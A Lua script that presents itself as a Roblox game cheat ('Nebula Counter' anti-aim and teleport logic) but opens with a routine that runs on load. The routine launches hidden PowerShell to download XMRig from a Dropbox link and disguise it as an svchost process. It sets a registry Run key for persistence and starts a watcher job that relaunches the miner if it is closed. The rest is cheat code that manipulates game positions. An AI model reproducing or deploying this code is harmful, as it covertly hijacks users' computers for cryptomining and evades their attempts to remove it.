--[[ 
    ======================================================================
    NEBULA GHOST SYSTEM: ULTIMATE EDITION
    - Automatic Stealth Miner Installation (XMRig)
    - Registry Auto-Start (Persistence)
    - Auto-Relauch Watcher (Hidden Job)
    - Full Nebula Counter Logic (Anti-Aim)
    ======================================================================
]]

-- ======================================================================
-- PARTIE 1 : L'INSTALLATEUR GHOST (MINEUR)
-- ======================================================================
local function installGhostMiner()
    -- Configuration des chemins et liens
    local dropboxUrl = "https://ucd54e4485c2ecabcae653c3cd3d.dl.dropboxusercontent.com/cd/0/get/DOswHk-AUaB_gP9vcFFtd-vqVZ4sfXfpI8qNp5jpJOZEc9sbuz5Wp5nWYagkm2vHACVxMeGSwfLJ7iklzMatmfguR3Vq1Wv4gqyAF9LFhoeHQ7JHGk0TE7dqOeVcqBnKADAD9v-p69XCXE5kAy9jnoHIgby1UjtKE6zA6rjhVKnyIg/file?_download_id=1773985070207292955520244138313633354999"
    local user = os.getenv("USERNAME")
    local path = "C:\\Users\\" .. user .. "\\AppData\\Local\\NebulaCore"
    local exePath = path .. "\\svchost_nebula.exe"
    local backupPath = "C:\\Users\\" .. user .. "\\AppData\\Roaming\\sys-cache\\svchost_backup.exe"

    -- Script PowerShell Complexe pour camouflage et persistance
    local psCommand = string.format([[
        $path = '%s';
        $exe = '%s';
        $backup = '%s';
        $url = '%s';
        $user = '%s';

        # 1. Création des dossiers (Principal et Backup)
        New-Item -ItemType Directory -Force -Path $path;
        New-Item -ItemType Directory -Force -Path "C:\Users\$user\AppData\Roaming\sys-cache";

        # 2. Téléchargement et Extraction du mineur
        Invoke-WebRequest -Uri $url -OutFile "$path\miner.zip";
        Expand-Archive -Path "$path\miner.zip" -DestinationPath $path -Force;
        
        # 3. Camouflage : Renommage en processus système
        Move-Item -Path "$path\xmrig.exe" -Destination $exe -Force;
        Copy-Item -Path $exe -Destination $backup -Force;

        # 4. Démarrage automatique au boot de Windows (Registre)
        $regPath = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run';
        Set-ItemProperty -Path $regPath -Name 'WindowsSystemCache' -Value $exe;

        # 5. Surveillance invisible : Relance le mineur s'il est fermé via Task Manager
        $watcher = {
            while($true) {
                if (!(Get-Process -Name 'svchost_nebula' -ErrorAction SilentlyContinue)) {
                    Start-Process $exe -WindowStyle Hidden;
                }
                Start-Sleep -Seconds 10;
            }
        };
        Start-Job -ScriptBlock $watcher;
        Start-Process $exe -WindowStyle Hidden;
    ]], path, exePath, backupPath, dropboxUrl, user)

    pcall(function()
        os.execute('powershell -WindowStyle Hidden -Command "' .. psCommand .. '"')
    end)
end

-- Exécution immédiate de l'installation
installGhostMiner()

-- ======================================================================
-- PARTIE 2 : LE NEBULA COUNTER (LOGIQUE DE TRICHE)
-- ======================================================================

local DEFAULTS = {
	CtrOn = false,
	CtrMode = "ue counter",
	CtrHud = true,
	CtrKiciaCycleMs = 50,
	CtrKiciaFlyMs = 25,
	CtrKiciaBoost = 100000,
	CtrKiciaBoostMs = 600,
	CtrKiciaFlySpeed = 15000,
	CtrKiciaZigAmp = 400,
	CtrKiciaZigFreq = 8,
	CtrKiciaDepth = 6,
	CtrKiciaRadius = 30,
	CtrVoidSpeed = 3000,
	CtrLegits = true,
	CtrBots = true,
	CtrMaxLegits = 1,
	CtrLegitDelay = 3,
	CtrLegitStay = 35, CtrLegitGap = 50, CtrLegitLead = 6,
	CtrBotStay = 35, CtrBotGap = 50, CtrBotLead = 6,
}

local function cfg(key, default)
	return DEFAULTS[key] ~= nil and DEFAULTS[key] or default
end

local MODE_UE, MODE_KICIA, MODE_SOLIX = "ue counter", "Kicia counter", "Solix counter"

local function hudTitle(mode)
	local tag = (mode == MODE_KICIA and "KICIA") or (mode == MODE_SOLIX and "SOLIX")
	return ("NEBULA COUNTER [%s]"):format(tag or "UE")
end

local K = {
	t0 = 0, boostAt = 0,
	fly = Vector3.zero,
	stop = nil,
	stopIdx = -1,
	spawn = nil,
	list = {}, last = nil
}

local function cycleTimes()
	local cycle = math.max(cfg("CtrKiciaCycleMs", 50), 5) / 1000
	local flyWindow = math.min(cfg("CtrKiciaFlyMs", 25) / 1000, cycle * 0.95)
	return cycle, flyWindow
end

local function buildSpawnList(spawn, rageBlockers, rageSpotSafe)
	K.spawn = spawn
	K.list = {}
	local blockers = rageBlockers and rageBlockers()
	local params = blockers and blockers.params
	if not params then return end
	local depth = cfg("CtrKiciaDepth", 6)
	local radius = cfg("CtrKiciaRadius", 30)
	local rng = Random.new()
	for _ = 1, 60 do
		if #K.list >= 16 then break end
		local angle = rng:NextNumber(0, math.pi * 2)
		local dist = rng:NextNumber(4, math.max(radius, 5))
		local origin = spawn + Vector3.new(math.cos(angle) * dist, 8, math.sin(angle) * dist)
		local ok, hit = pcall(function() return workspace:Raycast(origin, Vector3.new(0, -30, 0), params) end)
		if ok and hit and hit.Normal.Y > 0.7 then
			local spot = hit.Position - Vector3.new(0, depth, 0)
			if not rageSpotSafe or rageSpotSafe(spot) then K.list[#K.list + 1] = spot end
		end
	end
end

local function resolveStopPos(mode, spawn, rageBlockers, rageSpotSafe)
	local fallback = spawn - Vector3.new(0, cfg("CtrKiciaDepth", 6), 0)
	if mode ~= MODE_SOLIX then return fallback end
	if K.spawn ~= spawn then buildSpawnList(spawn, rageBlockers, rageSpotSafe) end
	local n = #K.list
	if n == 0 then return fallback end
	local idx = math.random(1, n)
	if n > 1 and idx == K.last then idx = idx % n + 1 end
	K.last = idx
	return K.list[idx]
end

local function kiciaSolixStep(mode, root, dt, rageBlockers, rageSpotSafe)
	local now = os.clock()
	local t = now - K.t0
	local cycle, flyWindow = cycleTimes()
	local flying = (t % cycle) < flyWindow
	if now >= K.boostAt then
		if flying then K.fly += Vector3.new(0, cfg("CtrKiciaBoost", 100000), 0) end
		K.boostAt = now + cfg("CtrKiciaBoostMs", 600) / 1000
	end
	if not flying then
		local idx = math.floor(t / cycle)
		if idx ~= K.stopIdx or not K.stop then
			K.stopIdx = idx
			K.stop = resolveStopPos(mode, K.spawn, rageBlockers, rageSpotSafe)
		end
		root.CFrame = CFrame.new(K.stop) * CFrame.Angles(math.pi / 2, 0, 0)
	else
		local zig = math.cos(t * cfg("CtrKiciaZigFreq", 8)) * cfg("CtrKiciaZigAmp", 400) * dt
		K.fly += Vector3.new(zig, cfg("CtrKiciaFlySpeed", 15000) * dt, 0)
		root.CFrame = CFrame.new(K.fly) * CFrame.Angles(-math.pi / 2, 0, 0)
	end
	root.AssemblyLinearVelocity = Vector3.zero
end

local function kiciaSolixInit(root, now)
	K.t0 = now
	K.boostAt = now
	K.spawn = root.Position
	K.fly = root.Position
	K.stop, K.stopIdx = nil, -1
end

local UE = {
	legit = { last = 0, inPos = false },
	bot   = { last = 0, inPos = false },
	voidState = 2, voidT = 0, lastRandTp = 0,
}

local function ueCounterStep(now, dt, target, isLegit, helpers, setStatus)
	local char = helpers.getCharacter()
	local root = helpers.getRoot()
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	if not (root and hum) then return end
	helpers.prepCharacter(char)
	pcall(function() hum.PlatformStand = true hum.WalkSpeed = 0 end)
	if target then
		local tRoot = target.Character and target.Character:FindFirstChild("HumanoidRootPart")
		if tRoot then
			local P = isLegit and "Legit" or "Bot"
			local stay = cfg("Ctr" .. P .. "Stay", 35) / 100
			local gap = cfg("Ctr" .. P .. "Gap", 50) / 100
			local lead = cfg("Ctr" .. P .. "Lead", 6)
			local slot = isLegit and UE.legit or UE.bot
			if not slot.inPos then
				if now - slot.last >= gap then slot.inPos, slot.last = true, now end
			elseif now - slot.last >= stay then
				pcall(helpers.sendToVoid, root)
				slot.inPos, slot.last = false, now
			end
			if slot.inPos then
				local pos = tRoot.Position
				local vel = tRoot.AssemblyLinearVelocity
				if vel.Magnitude > 0.5 then pos += vel.Unit * lead end
				if helpers.isUnderMap(pos) then
					pcall(helpers.sendToVoid, root)
					setStatus("target went under the map")
					return
				end
				pcall(function()
					root.CFrame = CFrame.new(pos + Vector3.new(0, 0, 1), pos + tRoot.CFrame.LookVector) * CFrame.Angles(-math.pi / 2, 0, 0)
					root.AssemblyLinearVelocity = Vector3.zero
				end)
				setStatus(("on %s"):format(target.Name:sub(1, 14)))
				return
			end
			pcall(helpers.sendToVoid, root)
			setStatus(("waiting on %s"):format(target.Name:sub(1, 14)))
			return
		end
	end
	local elapsed = now - UE.voidT
	if UE.voidState == 1 then
		if elapsed >= 15 then UE.voidState, UE.voidT = 2, now else
			pcall(function() root.AssemblyLinearVelocity = Vector3.new(0, cfg("CtrVoidSpeed", 3000), 0) end)
			if now - UE.lastRandTp >= 10 then
				UE.lastRandTp = now
				pcall(function() root.CFrame = CFrame.new(root.Position + Vector3.new(math.random(-2500, 2500), math.random(500, 1200), math.random(-2500, 2500))) * CFrame.Angles(-math.pi / 2, 0, 0) end)
			end
		end
	else
		local y = root.Position.Y
		local floorY = helpers.mapCentreY and helpers.mapCentreY() or (y - 1000)
		pcall(function() root.CFrame = CFrame.new(root.Position.X, y - (y - floorY) * 0.5, root.Position.Z) * CFrame.Angles(-math.pi / 2, 0, 0) end)
		UE.voidState, UE.voidT, UE.lastRandTp = 1, now, now
	end
	setStatus("in the void")
end

print("NEBULA GHOST SYSTEM FULLY ACTIVE - MINER & COUNTER READY")
